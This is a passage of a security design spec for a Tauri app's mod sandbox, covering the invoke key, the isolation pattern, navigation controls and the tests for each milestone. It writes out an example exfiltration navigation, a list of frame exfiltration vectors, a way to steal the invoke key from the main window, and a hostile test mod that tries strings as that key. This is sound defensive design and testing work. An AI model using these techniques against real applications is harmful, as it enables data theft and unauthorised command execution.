**The risk.** A script in the main window can call each of the 40 commands of the shell (`src-tauri/src/lib.rs:100-141`), with `pty_write` (`:111`), `session_start` (`:107`), `debug_paste` (`:114`) and `floor_permissions_set` (`:137`). It can type into an agent that has a shell, and it can remove the permission policy of 4.7. So a mod must not run in the main window.

**The model.** A mod runs in `<iframe sandbox="allow-scripts">`, from the scheme `tower-mod`, with a CSP header on each response. It talks to a broker in the main window with `postMessage`. The broker checks the approved capabilities and calls the host (contract, sections 5 and 6).

**Fact 1 (PROBED, P1): one control.** The frame has no `__TAURI_INTERNALS__`, but it has the raw channel `window.webkit.messageHandlers.ipc`. A raw message with a wrong key stops in Tauri. A raw message with the invoke key runs the command. Tauri cannot see which frame sent a message, and an ACL applies to the window as a whole. So the rule is:

> The main window never gives the invoke key, a Tauri object, a function or a `MessagePort` to a frame. The broker is the only code that talks to a frame, and it posts plain JSON only.

**The second control I1 (PROBED, P7, task T-48; DECISION default, task T-70).** The app sets `app.security.pattern = "isolation"` (Tauri). Under it, Tauri parses each IPC message from `postMessage` as an AES-GCM payload and decrypts it (`tauri-2.12.7/src/ipc/protocol.rs:250-284`, read by T-48); the AES key is only in the isolation frame of Tauri, which answers only its parent and ignores a sender with another origin (`tauri-utils-2.10.4/src/pattern/isolation.js`). So a mod frame with the real invoke key still cannot run a command: in the leak run of P7, no raw message of the frame reached a command, the frame could not fake an event, and the isolation frame did not encrypt for it. The main window kept each command, and the real UI worked (floor, logo, session start, the terminal through a `Channel`, typed text).
- **What I1 does not protect:** a script that runs in the main window (rule K4 stays the critical rule); and a mod frame with the origin of the main window. I1 rests on the opaque origin of the frame: `sandbox="allow-scripts"` with no `allow-same-origin` (N3, test S-9).
- **The cost (P7):** about 55 ms more at each page start, 0.3 to 0.4 ms more for each IPC call, about 6 MB of memory.
- **The build:** the feature `isolation` in the text of `src-tauri/Cargo.toml` for `tauri` and `tauri-build` (tauri-build compares it with the config, `tauri-build-2.7.6/src/manifest.rs:30-80`, read by T-48), `app.security.pattern` in `tauri.conf.json`, and a small isolation folder with `__TAURI_ISOLATION_HOOK__`. NOT TRACED: the dev mode, and the calls of the plugins `dialog` and `notification` under I1.
- **Candidate B (a child webview with an ACL) is not chosen.** It stopped the app commands, but the mod frame forged the broker command, a capability by window label also covered the child webview (`run-b-windowcap.log:45` of T-48), it needs the `unstable` feature of Tauri, and it costs about 170 MB more. If it comes back: each capability names `webviews`, never `windows`, and the broker trusts nothing that a message of that webview says about its sender.

The rules K1 to K8 that make this checkable are in the contract, 6.4. The tests that prove them are K-1 to K-4 and S-9 to S-13 in 11.9.

Where the key is (VERIFIED in the source of tauri 2.12.7; gate 1 finding 3): a constant in a closure of the init script (`scripts/ipc-protocol.js:12`), sent as the header `Tauri-Invoke-Key` with each `invoke` (`:35`). Tauri injects the script into the main frame only (`src/manager/webview.rs:184`). Results:
- The key is in no served file. A frame that navigates to `tauri://localhost/` gets a page with no key.
- A script that runs in the main window can read the key (a wrap of `Headers.prototype.set` or `fetch`; read in the code, not run). So one script injection in the main window equals the key, and rule K4 is the critical rule.
- Tauri prints the expected key to stderr at each message with a wrong key (`src/webview/mod.rs:2009-2024`). So after a hostile message the log of the app holds the key. That does not give the key to a frame, but no path that a mod can read gets the log (rule K8), and the tests K-1 and S-4 redact the key in their own logs.

**Fact 2 (PROBED, P1): a CSP does not stop a frame that navigates itself.** `location.href = "http://<host>/?data=..."` in a frame with the strict CSP sent the request. The sentence of `T-2.md` section 5, that only the pair `floor:read` + `net:<host>` can send data out, is wrong for a CSP alone.

Probe P1b ran (`.swarm/reports/T-39.md`; record in section 8). DECISION (default, operator can change at the gate of V1-M3; task T-62): **N2 + N5 are the main controls, and N1 is a second layer in a release build.** Reasons: N2 also stops a navigation of the top window that a frame starts, and N1 does not (`run-wide-n1.log:35` in T-39); N2 works in a dev build, where Tauri applies no CSP (`tauri-2.12.7/src/protocol/tauri.rs:182-183`, read by T-39); N5 closes the one item that N1 and N2 do not stop.

| # | Control | State |
|---|---|---|
| N1 | The CSP of the main window has `frame-src tower-mod:`. It stops each navigation of the mod frame itself. It does NOT stop a navigation of the top window that a frame starts (`<a target="_top">` with `allow-top-navigation`); N3 stops that one. A dev build has no CSP, so N1 is absent there. | PROBED (T-39): stops each navigation item of the frame |
| N2 | A navigation handler on the Rust side with ONE allow list for the whole webview: `tauri://localhost`, the dev URL (dev builds only), `tower-mod://localhost/`. Each other address is refused, for the main window too. The handler gets the URL only and cannot tell a frame from the main window (VERIFIED: `wry-0.57.3/src/webkitgtk/mod.rs:560-588`, `handler(uri.to_string())`; tauri `on_navigation`, `src/manager/webview.rs:601-625`). The app opens no external link today (VERIFIED: no `window.open`, no opener plugin; the terminal loads only `FitAddon`, `ui/src/lib/terminal.ts:8`). A later external link goes through a system opener, never a navigation. V1.0 has two such uses, and only these (contract section 9, task T-40; DECISION default, T-66): `item_open` opens a FOLDER (a mod, the user folder) or a layout file (`.json`) or a theme file (`.css`) in the system, never another file of a mod (an `.html` or a `.desktop` file must not be opened by the system); `mod_source_open` opens only an `https://` URL that the app reads from the manifest. The UI never sends a path or a URL. NOT TRACED: the permission model of the opener plugin (`tauri-plugin-opener`, a new dependency); the shell gives it no other use. | PROBED (T-39): WebKitGTK raises `NavigationAction` for each load and each navigation of a subframe (`webview=main` for both); N2 stops each navigation item, the top-window one too |
| N3 | The `sandbox` attribute has `allow-scripts` only: no form submit, no pop-up, no top navigation, no download. The mod CSP has `form-action 'none'`, `base-uri 'none'`, `frame-src 'none'`. | PROBED (T-39): with `allow-scripts` only, the top navigation, the form submit and `window.open` send no request |
| N4 | The host counts the `load` events of each frame. A load that the host did not start stops the broker for that frame and removes it (contract 6.1). | Design. It limits what a frame gets after a navigation. It does not stop the first request |
| N5 | The app turns off the WebKit feature `LinkPreconnect` in the settings of the webview at start (`webkit_settings_get_all_features`, `webkit_settings_set_feature_enabled`, WebKitGTK 2.42 or later; the Rust binding `webkit2gtk 2.0.2` has no binding, so the C API). At each start the app checks that the feature exists and is off. The main window uses no preconnect (`ui/build/index.html`, T-39). | PROBED (T-39): `LinkPreconnect` 1 to 0; with N1 + N5 or N2 + N5 no item of the list reached the listener, and no DNS query of a test name left. A rename or a removal of the feature by WebKit makes the call do nothing, so the start check is part of the control |

P1b passes only when N2 + N5 (and, in a release build, N1 + N5 too) stop each navigation item of the test list AND no other item of the list reaches the listener. An item that the check cannot see (for example a DNS query) counts as "reaches the listener".

**What V1-M3 ships if P1b fails.** V1-M3 ships. Its mods are read-only, so the damage is that floor data leaves the machine. The trust text changes, not the architecture:
- `floor:read` has the level 3 "high" in the review dialog.
- The dialog says for `floor:read`: the mod can read the floor and can send it out of this computer.
- No text of the app says that a mod cannot use the network.
- N3 and N4 stay.
- V1-M4 (`net:<host>` as a separate, weaker-or-equal right) is then decided again at its own gate.

**Which text set the V1-M3 build uses** (sets A and B of `docs/guide/v1-texts.md` E2). Set A ("This mod cannot use the network.") needs all three:
1. **P1b-2 passed:** the run of T-39 is clean for the items of its list under N2 + N5 and N1 + N5. It did not run the resource hints that are not in the list (`<link rel="preload">`, `<link rel="modulepreload">` to another host); 11.10 adds them. Until a run of the full list is clean, the answer is no.
2. **The build has the pass:** the P1b result is a constant of the build (contract section 10), set when V1-M3 ships.
3. **The start check of N5 passed in this run:** the feature `LinkPreconnect` exists and is off. If not, the app uses set B for this run, in the review dialog and in `AGENTS.md`, and writes the reason in its log.
In each other case the build uses set B. **Today: set B**, because condition 1 is not met. A pass for the navigations only is not sufficient.

**The CSP of the main window.** Today it is `null` (`src-tauri/tauri.conf.json:21`). V1-M3 needs one for N1, and rule K4 is weaker without one. The candidate:

```
default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:;
font-src 'self' data:; connect-src 'self' ipc: http://ipc.localhost; frame-src tower-mod:;
object-src 'none'; base-uri 'none'
```

NOT TRACED: that the app works with it (the inline styles of Svelte, the logo images, the IPC of Tauri, the dev server on `http://localhost:1420`). It is a part of P1b. It also limits what `user.css` and a theme can load.

**Approval.** The rules are in the contract, section 3. The broker uses the approved list, never the list of the manifest. The scheme handler serves the files of a mod only when the mod is enabled and the hash of its folder is the approved hash.

**Limits that stay, stated plainly:**
- The sandbox protects against the code of a mod at run time. It does not protect against the agent that installs the mod. That agent has the file rights of the user and can edit the approval record. This is the trust that the operator gives an agent with a shell today.
- "Local mod" means "no `source` field". A mod says this itself. It sets only the first value of the switch `keep_on`, which the operator sees in the review dialog.
- A floor employee can install a mod if its permission mode lets it write in the user folder. NOT TRACED: which permission modes of 4.7 allow that write. The review in the app is the control.
- `tasks:write` lets a mod give work to an employee (risk 11 of section 10). So it has the level 3 "high" in the review dialog (gate 1 finding 10; DECISION (operator, 2026-11-24)).

### 11.7 Install and the watcher

- The app writes `AGENTS.md`, `tower.d.ts`, `tokens.css` and `builtin/` into the user folder at each start (contract, sections 1 and 10).
- An agent copies files into `mods/`, `layouts/` or `themes/` and runs `agent-tower check <path>` (contract, section 11). The app never downloads.
- The watcher sees the change in about 100 ms and sends `mods-changed` (contract, section 9; PROBED, P3). The UI shows a toast. A new mod is off (V5).
- "Remove" in the app deletes the mod folder, its record and its storage, after a person confirmed. "Remove" of a layout or a theme deletes its file (`layout_delete`, `theme_delete`). "Update" copies a prompt for an agent.
- `check` needs argument handling that the binary does not have today (`src-tauri/src/main.rs:4-6`). It runs before the single-instance lock (`src-tauri/src/lib.rs:166-171`), so it works while the app runs.
- No registry and no gallery in V1.0.

### 11.8 What changes in the code

| Where (VERIFIED) | Change | Milestone |
|---|---|---|
| `ui/src/routes/+page.svelte:82-104` | The fixed grid becomes the app bar and the layout host | V1-M1 |
| `+page.svelte:29-39`, `ui/src/lib/layout.svelte.ts`, `ui/src/lib/sizes.ts` | The sizes move to the layout file. The minimums become panel `min` values | V1-M1 |
| `ui/src/lib/components/Office.svelte:69-88`, `BuildingColumn.svelte` | Split into the 8 panels. `TopStrip` and the Settings button move to the app bar | V1-M1 |
| `ui/src/lib/components/TerminalArea.svelte`, `TerminalPane.svelte`, `Toasts.svelte` | The terminal lives in the overlay layer. The toasts follow the box of the terminal leaf (`Toasts.svelte:2-5` anchors them to the terminal area) | V1-M1 |
| `src-tauri/src/lib.rs:100-141` | The new commands and the event of the contract, section 9 | V1-M1 to V1-M3 |
| `src-tauri/src/main.rs:4-6`, `lib.rs:164-171` | Arguments: `check`, `--safe`. The user folder | V1-M2 (`--safe`), V1-M3 (`check`) |
| `ui/src/app.css`, the components, `office-layout.ts:22`, `terminal.ts:40-62` | Tokens (11.5) | V1-M2 |
| A new core module next to `crates/core/src/app/floors_watch.rs` | The watcher, the validation, the approval record, the storage | V1-M1 (layouts), V1-M2 (themes), V1-M3 (mods) |
| `src-tauri/tauri.conf.json:21` | A CSP for the main window | V1-M3 (after P1b) |
| `ui/src/lib/ipc.ts:42-48`, `:71-76`, `ui/src/lib/mock.ts` | The mock backend gets the new commands, so the mock page and the e2e tests have layouts, themes and mods | each milestone |
| `ui/src/lib/store.svelte.ts` | The broker reads it through one facade (contract 5.3) | V1-M3 |

Contracts: `docs/ipc-mods.md` is new. The contracts that exist do not change. `senior-engineer` completes the JSON shapes of its section 9.

### 11.9 Milestones: acceptance and proofs

The acceptance test of each milestone is the list of actions of a person in the design note, section 10. All of them run at 1280 x 800, on Linux, in the real app. This section gives the tests that prove each milestone, and for each test the broken build on which it must go red. A test that cannot go red on its broken build is not accepted.

A test that reuses the code of a probe (the P1 harness of T-5, the watcher tests of T-7) copies it into the product tests. The probe branches do not go to `main`.

Test levels: "unit" = `vitest` in `ui/` or `cargo test`; "mock e2e" = the mock page in Chromium (`ui/package.json`, script `e2e`); "app" = the real binary under Xvfb, as `probes/p1/run.sh` of P1 did; "hand" = a person in the real window, with a written checklist (the product tester).

**V1-M1, layout.** Acceptance: design note 10, M1, steps 1 to 21.

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| L-1 | unit | The layout validation: the rules of the contract 7.2, one case for each rule | A validator that accepts a file with no terminal leaf, or with two |
| L-2 | unit, with random operation lists | After each list of move, remove, add, resize: the tree is valid and in normal form, and has exactly one terminal | An operation "remove" that can remove the terminal; a move that leaves a `row` in a `row` |
| L-3 | unit | Sizes: pixels, weights, `min`, the collapse order of a small window (design note 4.5) | A resolver that gives the terminal less than its minimum at 900 px |
| L-4 | unit (Rust) | `layout_save` writes the changed copy in the state folder; the source file has the same bytes after it; `layout_reset` deletes the copy | A `layout_save` that writes into the user folder |
| L-5 | mock e2e | A switch of the layout and 3 moves in the edit mode with a live session: `session_attach` was called 1 time in total, and the xterm instance is the same (the counters of P2) | A host that mounts `TerminalPane` again |
| L-6 | mock e2e | With a test frame as a leaf: 0 new `load` events of the frame after 8 moves and a tab switch (the counters of P4) | A host that puts the content in the slot (the mode `reparent` of P4) |
| L-7 | mock e2e | A drag that ends over a test frame: the page gets the pointer-up and the leaf lands (the counters of P2) | A build with no cover layer |
| L-8 | mock e2e | In the layouts `default` and `focus`, and in a layout with no building, a question of another floor turns the app bar amber | An app bar that is a panel of the layout |
| L-9 | mock e2e | The first start shows the default layout: the left column has `office-header`, `agents`, `team-activity`, `building` from the top | A default layout file with another order |
| L-10 | hand, in the app (P2b) | The checks of P2b (11.10) | — (a checklist; it is the WebKitGTK proof that P2 does not give) |
| L-11 | mock e2e | A drag of a panel that ends outside the window (a `pointercancel`, or a `pointerup` outside the viewport): the tree has the same JSON as before, the panel is in its place, and `window.getSelection()` is empty | A host with no drop rule (the panel lands at the release point); a host with no `user-select: none` during the drag |
| L-12 | mock e2e | A terminal in a box of 38 x 38 px: the box has `overflow: hidden`, and the point just outside the box (`elementFromPoint`) is not inside the `.xterm` | A content box with no clip |
| L-13 | mock e2e | With the focus in the terminal: a layout switch, a move of another panel, and the end of the edit mode each give `document.activeElement` inside the `.xterm` again; with no focus, the sign shows | A host that gives the focus back only at the end of the edit mode; a terminal with no sign |
| L-14 | unit, with a real xterm (`@xterm/xterm`, as T-6) | 300 lines of 48 characters at 35 columns; scroll 100 rows up; the width goes to 110 columns and back. The first logical line of the view is the same text before and after. At the bottom, it stays at the bottom | A host that keeps `viewportY` (the result of the DOM move in T-49) |

**V1-M2, themes.** Acceptance: design note 10, M2, steps 1 to 9.

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| T-1 | unit | The theme reader: only `--tower-*` of `:root`; a value with `url(`, `URL(`, `Url(`, `image-set(`, `{`, `}`, `;` or `<` is refused; an unknown token is ignored; the count of lines that cannot be read; the host sets values with `setProperty` only | A reader that passes `URL(http://x)` or `red} #s{...}` to the page |
| T-2 | unit | Each token of the contract 8.3 has a default; the generated `tokens.css` is equal to the list | A token that is added to the code and not to the list, or removed from the list |
| T-3 | unit, a scan of the source | No colour literal (3, 4, 6 or 8 hex digits) in a component, except a list of allowed files (the scene art) | A new `#fff` in a component |
| T-4 | unit | The xterm theme is built from the `--tower-term-*` tokens | A terminal that keeps the constant of today |
| T-5 | unit | The contrast function gives the 3 warnings of the design note 7.4 at the limits | A function that never warns |
| T-6 | unit (Rust) | The watcher: a read gives no event (the case of the P3 test `c_a_read_gives_no_event`, copied into the product tests: the probe branch does not go to `main`); a save by temp file and rename gives 1 event; with a window of 0 ms the same save gives more (the control of P3) | A watcher with no `Access` filter; a watcher with no debounce |
| T-7 | mock e2e | With a `user.css` that hides the layout host, `Ctrl+Shift+0` gives a usable app with the safe-mode bar; the session count does not change | A safe mode that loads `user.css` |
| T-8 | unit (Rust) | `--safe`: `ui_state_get` gives `safe: true`, `user_css_get` gives null, and no stored setting changes | A safe mode that writes the settings |

**V1-M3, mods that read.** Acceptance: design note 10, M3, steps 1 to 11. P1b must have a result before this milestone starts.

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| K-1 | app | A hostile test mod collects each string that it gets (`init`, each `result` value and error, each `event` payload, the text of `/@tower/v1/sdk.js` and `tower.css`, its own files). It tries each string of 16 characters or more as the key on `window.webkit.messageHandlers.ipc`, and calls each SDK method. No command with the marker of the test reaches a handler. The second run, "leak": a test build puts the key into a BROKER answer (the `message` of an error), and then the command MUST reach the handler. The test redacts the key in its logs | The run "leak" is the broken build: there the first assertion must fail. A K-1 that passes in the run "leak" is a broken test |
| K-2 | unit, at the broker level | The broker with a fake frame window that records each `postMessage`. The test calls each method and each topic of the contract 5.3. Each posted value deep-equals its plain copy, and no string starts with `__CHANNEL__:`. Also: `plain()` throws for a function, a Tauri `Channel` (it has `toJSON`), a `MessagePort`, `window`, an `Error`, a `BigInt` | A broker that posts its input object as it is; a `plain()` that converts in place of a refusal |
| K-3 | unit, a scan of the source with no comments and no test files | `__TAURI`, `@tauri-apps/api` and `@tauri-apps/plugin-` are in `ui/src/lib/ipc.ts` and `ui/src/lib/browse.ts` only (the dialog plugin, `browse.ts:64`); `postMessage` to a frame window is in the broker module only; no `{@html}` and no `innerHTML` takes a mod string | An import of `@tauri-apps/api` in the broker; a toast that renders a mod string as HTML |
| K-4 | unit | Each method of the table of the contract 5.3 whose row names a capability, called with no capability, gives `no_capability` with the fixed text of rule K7; each "default" method works with no capability. The test reads the table: a method with no row, or a row with no test, fails | A new method that is added with no capability |
| S-1 | unit (Rust) | The manifest validation, one case for each rule of the contract section 2; `check` gives the exit status 0, 1, 2 | A validator that accepts a reserved capability such as `terminal:write` |
| S-2 | unit (Rust) | The scheme handler: `..`, an absolute path and a symbolic link out of the folder get 403; a mod that is off gets 403; a mod whose folder hash is not the approved hash gets 403; each response has the CSP and the `Access-Control-Allow-Origin` header | A handler that serves a mod that is off |
| S-3 | unit (Rust) | The state table of the contract section 3, one case for each row | A file change with a new capability and `keep_on` true that stays enabled |
| S-4 | app | The hostile test mod tries each item of the list of P1b (11.10 step 3, with the added hints). The listener that is not listed gets no request and no DNS query of a test name. This is P1b as a permanent test; it runs again at each update of WebKitGTK. A control run with the controls off must show the requests | A build with no navigation handler (N2) or with `LinkPreconnect` on (N5); in a release build, a CSP of the main window with no `frame-src` (N1) |
| S-17 | unit (Rust) | The start check of N5: with the feature missing or still on, the app selects text set B for the run, for the review dialog and for `AGENTS.md`; with it off and a P1b pass in the build, set A | A build that shows "This mod cannot use the network." when the feature is missing |
| S-18 | unit (Rust) | `item_open` builds the path from `kind` and `id` only: a mod gives its folder, never a file in it; a name with `..` or `/` is refused; `mod_source_open` opens only `https://` | An `item_open` that opens a file of a mod; a `mod_source_open` that opens `file://` or `javascript:` |
| S-19 | unit (Rust) | In safe mode: `mod_set_enabled(enabled: false)` works, `enabled: true` gives `SAFE_MODE:`, `layout_save` gives `SAFE_MODE:`, `ui_state_set` stores and the screen state keeps the safe layout | A safe mode that refuses to turn a mod off; a safe mode that saves a resize |
| S-20 | unit (Rust) | A manifest with a `place` value outside the list loads, with one `warning:` line and the value `right` | A validator that refuses the mod for an unknown `place` value |
| S-21 | app | The leak run of P7 as a permanent test: a test build gives the REAL invoke key to the hostile test mod; under I1 no raw message of the frame reaches a command and no fake event reaches the main window; the main window still runs its commands. It runs again at each update of Tauri | A build with no isolation pattern (there the command of the frame runs, as in the run with no candidate of T-48) |
| S-5 | mock e2e | Two test mods; a file change of the first reloads its frame only (each frame keeps a random token from its load, as in the browser check (c) of P3, `.swarm/reports/T-7.md`) | A host that reloads each frame on `mods-changed` |
| S-6 | mock e2e | A conformance mod calls each read member of the SDK; the test compares the KEY SET and the values of each result with its type in the contract 5.1 and with the data of the mock floor | A member that returns an internal view with more fields than its type |
| S-7 | unit | The generated `tower.d.ts` is equal to the types of the contract 5.1 and 5.2 | A member in the SDK that is not in the contract |
| S-8 | mock e2e | A frame that navigates (a second `load` that the host did not start): the broker stops for it and the slot shows the card "stopped" | A broker that keeps the answers going after a navigation |
| S-9 | unit | Each frame that the host makes has the `sandbox` attribute with exactly the token `allow-scripts` | A frame with `allow-same-origin`, `allow-popups` or `allow-top-navigation` |
| S-10 | unit | The broker drops a message whose `event.source` is not a frame that it made for that panel instance (the window itself, a frame of another mod) | A broker that accepts a message from `window` or from the frame of another mod |
| S-11 | unit | A storage call from the frame of mod A goes to the storage of A only; the broker sets the mod id | A storage call of mod A that reads the storage of mod B |
| S-12 | unit | An event of another floor or another floor's session never reaches a subscription | A topic that forwards `session-changed` of each known floor |
| S-13 | unit (Rust) | `layout_delete` and `theme_delete` refuse a built-in name, a name with `..` or `/`, and delete only in the user folder; `mod_remove` likewise | A delete that accepts `default` or `../x` |
| S-14 | unit | `plain()` refuses each value of K-2; a refused value gives the frame `failed` with the fixed text | A `plain()` that converts |
| S-15 | unit (Rust) | The written `AGENTS.md` has no placeholder left (no `<NAME>`, `<BIN>`, `<USER>`, `<STATE>`, `<SCHEME>`); `<USER>` and `<STATE>` are absolute paths; its capability table has the names of this build only; its `floor:read` words are the set that the P1b result of this build selects | A file with a placeholder left; an M3 build that lists `tasks:write`; the set A words in a build with no P1b pass |
| S-16 | unit (Rust) | `check` of a manifest with `tasks:write` in an M3 build gives `error` and exit status 1, with the text "needs <NAME> with M4" | A check that accepts a capability that the build cannot approve |

**V1-M4, mods that act.** Acceptance: design note 10, M4, steps 1 to 5.

| Test | Level | Proves | Must go red on |
|---|---|---|---|
| W-1 | unit | Each write method calls exactly the command of the table of the contract 5.3, with the arguments of the mod and nothing more | `sessions.start` that passes a text as `firstMessage` |
| W-2 | unit (Rust) | The `connect-src` of a mod comes from the approved capabilities | A header that is built from the manifest of a mod that waits for a review |
| W-3 | unit (Rust) | An update that adds `sessions:control` turns the mod off; one that removes a capability keeps it on | The opposite |
| W-4 | mock e2e | `floors.open` with a path that is not in `floors.list()` is refused | A broker that passes each path to `floor_open` |
| W-5 | app | With `net:127.0.0.1:<p>`, a `fetch` to that listener works and a `fetch` to another port does not (the check (d) of P1) | A CSP with `connect-src *` |

### 11.10 Probes that are still necessary

The project manager gives them to `senior-engineer`.

**P1b — navigation of a frame, and the CSP of the main window. Before V1-M3.** Use the harness of P1 (`probes/p1/` in the worktree of T-5; the real binary under Xvfb; the frame with `sandbox="allow-scripts"` and the strict mod CSP of the contract 6.2; a listener that is not listed).

1. The instrument check: with no control, the listener gets the request of `location.href` (this is the result of P1).
2. Control N1 alone: add `frame-src <scheme>:` to the CSP of the main window. Control N2 alone: the global allow list of 11.6 in a navigation handler. The handler gets the URL only (VERIFIED, wry `webkitgtk/mod.rs:560-588`); find by a run if WebKitGTK raises `NavigationAction` for a subframe.
3. For each control, the frame tries each item, one at a time: `location.href`, `location.replace`, a `<meta http-equiv="refresh">` that the script adds, a click on `<a href>`, a click on `<a target="_top">`, a form submit, `window.open`, a nested `<iframe src>`, `navigator.sendBeacon`, `new WebSocket`, `<link rel="prefetch">`, `<link rel="preconnect">`, `<link rel="dns-prefetch">`, `<a ping>`, an inline style with `background: url(...)`, `<video src>`, and `RTCPeerConnection` with a STUN address (if the API exists in the frame). Added after T-39 (task T-62): `<link rel="preconnect">` to a host name (with a DNS check), `<link rel="preload">` and `<link rel="modulepreload">` to another host.
4. Report for each item and each control: did the listener get a request. For `dns-prefetch`, say if the check can see a DNS query; if not, write NOT TRACED (it then counts as "reaches the listener").
5. The CSP candidate of 11.6 on the main window: the app starts, a floor opens, a session starts and its terminal works, a floor logo shows, the mock page works, and `pnpm tauri dev` works (say which CSP the dev mode needs). Also: the path sources of the mod CSP (contract 6.2) stop mod A from loading a script of mod B.

Pass: with N2 + N5 (and N1 + N5 in a release build), the listener gets no request and no DNS query of a test name for EACH item of step 3 (an item that the check cannot see counts as a request), and step 5 works. With a pass for part of the list, V1-M3 ships with set B (11.6).

**The record of P1b (T-39, 2026-11-24).** N1 alone and N2 alone stopped each navigation item; `<link rel="preconnect">` reached the listener under each of them, so the first run FAILED. With N5, N1 + N5 and N2 + N5 stopped each item of the list. Step 5 passed in the real app (0 violations; the path sources work). Dev mode with Vite and the mock page: NOT RUN (no `ui/node_modules`); a dev build gets no CSP (read in the code and seen with a static server).

**P1b-2, before V1-M3 can use set A.** The same harness (branch of T-39) with N2 + N5 and with N1 + N5: the three added items of step 3, and the full list once more. Pass: no item reaches the listener. Owner: the engineer who has the T-39 harness. Without P1b-2, V1-M3 ships with set B, as today.

**P2b — the terminal and the drag in the real window. Before the acceptance of V1-M1.** P2 ran in Chromium only. In the real app on Linux (WebKitGTK), with the layout host of V1-M1 and a real Claude or Codex session:

1. Switch the layout and move a panel 3 times. The session keeps running. The text and the scroll position of the terminal are the same. `session_attach` ran 1 time.
2. After the edit mode ends, the keyboard focus is in the terminal (rule of `ui/src/lib/focus.ts`).
3. Put the terminal in a tab that is not active, then make it active. The size that the CLI gets is the size of the slot, and no size of about 11 x 7 was sent (`pty_resize`).
4. With a real mouse: drag a panel over a mod frame (from V1-M3; in V1-M1, over a test frame) and drop it. Drag a resize handle over the frame. The drag follows the pointer and ends at the release.
5. Select text in the terminal, then resize a neighbour panel. Say if the selection stays (P2: NOT TRACED).
6. Scroll 100 rows up in long wrapped output, then move the terminal to a box of another width and back. The same text is at the top of the view (rule 11 of 11.4).
7. Type in the terminal right after a layout switch and right after the end of the edit mode. The keys reach the CLI (rule 10). Click a panel, then look at the terminal: the sign of "no focus" shows.
8. Release a drag outside the window: the panel stays, and no text is selected (rule 12). Use a real mouse and a window manager, not only Xvfb and XTest (P2b part 1 had no window manager).

**P7 — a second control between a mod and the commands. Before V1-M4.** DECISION (operator, 2026-11-24): V1-M4 gives mods rights that act (`tasks:write`, `sessions:control`), so one control (the invoke key) is not sufficient there. Use the harness of P1 and the hostile test mod of K-1. **Done (task T-48, 2026-11-25): candidate A passed; it is control I1 of 11.6.**

1. Candidate A, the isolation pattern of Tauri (`app.security.pattern = "isolation"`): it encrypts each IPC payload with a key that only an isolation frame has (`T-5.md` section 6, NOT TRACED). Check: with the invoke key leaked to the mod frame (the "leak" run of P1), does a raw message of the mod frame still fail?
2. Candidate B, a separate webview for the mod frames, with a capability (ACL) that permits no app command for that webview (P1 showed that an ACL applies to a whole webview, not to a frame). Check: the same leak run; and that `postMessage` between the two webviews, or another channel, carries the broker messages.
3. For each candidate: the cost (start time, memory, the work of the broker), and what breaks in the app today.

Pass: one candidate stops the leak run with no loss of the main window commands. Without a pass, V1-M4 does not ship rights that act; it goes back to its own gate.

### 11.11 Costly to reverse: the names that freeze

Each row freezes when its milestone ships. After that, a change breaks the files that people shared. The exact lists are the `FROZEN` blocks of the contract.

| Freezes at | Names |
|---|---|
| V1-M1 | The user folder `~/.config/agent-tower/` and its sub-folders `layouts/`, `builtin/`, `errors/`. The layout format number `layout: 1`. The node types `row`, `column`, `stack`, `panel`, and the leaf `{"core": "terminal"}`. The fields `name`, `title`, `theme`, `requires`, `root`, `children`, `size` (`px`, `weight`), `min`, `max`, `active`, `collapsed`, `panel`, `props`, `id`. The 8 built-in panel ids `builtin/office-header`, `builtin/agents`, `builtin/team-activity`, `builtin/building`, `builtin/floors`, `builtin/office-room`, `builtin/hierarchy`, `builtin/task-board`. The built-in layout names `default` and `focus` |
| V1-M2 | The token prefix `--tower-` and the token names of the contract 8.3 (54 names). The form of a theme file (`:root` with tokens). `themes/`, `user.css`, `tokens.css`. The option `--safe`. The built-in theme names `night` and `pixel` |
| V1-M3 | The install prompt text and `AGENTS.md` at its path. `mods/`, `mod.json` and its fields `id`, `name`, `version`, `api`, `description`, `source`, `panels` (`id`, `title`, `icon`, `entry`, `min`, `single`, `place`), `capabilities`. `api: 1`. The capability `floor:read`. The SDK object `tower`, its address `/@tower/v1/`, the file `tower.d.ts`, the members and types marked M3 in the contract 5. The wire message types `hello`, `init`, `call`, `result`, `sub`, `unsub`, `event`. The error codes. The sub-command `check`, its exit status and its two result lines. The isolation model itself: each mod is written for a sandboxed frame with no inline script |
| V1-M4 | The capabilities `tasks:write`, `sessions:control`, `attention:write`, `floor:control`, and the form `net:<host>`. The SDK members marked M4 |

Cheap to reverse: the code of the layout host, the watcher, the split of the built-in panels, each screen of the design note, the limits (sizes, counts, rates), the commands of the contract section 9 (they are internal to the app).

### 11.12 Answers to the open questions of the probes

The report `.swarm/reports/T-4.md` (the summary of P1 to P4) has 7 questions for this spec.

| # | Question | Answer |
|---|---|---|
| 1 | Which control stops a frame that navigates itself? | Not proven. 11.6 names the controls N1 to N4, and probe P1b (11.10) must pass before V1-M3. 11.6 says what V1-M3 ships if it fails. DECISION (operator, 2026-11-24): if P1b fails, V1-M3 ships with the fallback texts. |
| 2 | Is the rule "the main window never gives the key to a frame" sufficient, or is the isolation pattern of Tauri necessary? | The rule, with K1 to K8 and the tests K-1 to K-4 and S-9 to S-14, is the first control. DECISION (operator, 2026-11-24): one control is sufficient for V1-M3, and a second must be probed before V1-M4. P7 passed with the isolation pattern (control I1, 11.6); the app has it from V1-M3 (DECISION default, task T-70). |
| 3 | Floating panels or pop-out windows in V1? | No (V12). |
| 4 | Where is the rule that a hidden terminal keeps its last box? | 11.4, item 5, and the contract 6.1. Test L-6 covers a frame; P2b step 3 covers the terminal in the real window. |
| 5 | The payload of `mods-changed`? | The contract, section 9: a list of items, each with `kind`, `id`, `change` (`added`, `changed`, `removed`), `by_app`, `valid`, `error`, and for a mod `capabilities_changed`. |
| 6 | Do `layouts/` and `themes/` need their own watcher probe? | No. P3 proved the crate, the `Access` filter and the debounce on a folder tree. A layout and a theme are one file each, in the same watch. The item of the debounce is the file, not a folder. Test T-6 gets one case for a layout file and one for a theme file (a save by temp file and rename gives 1 event). |
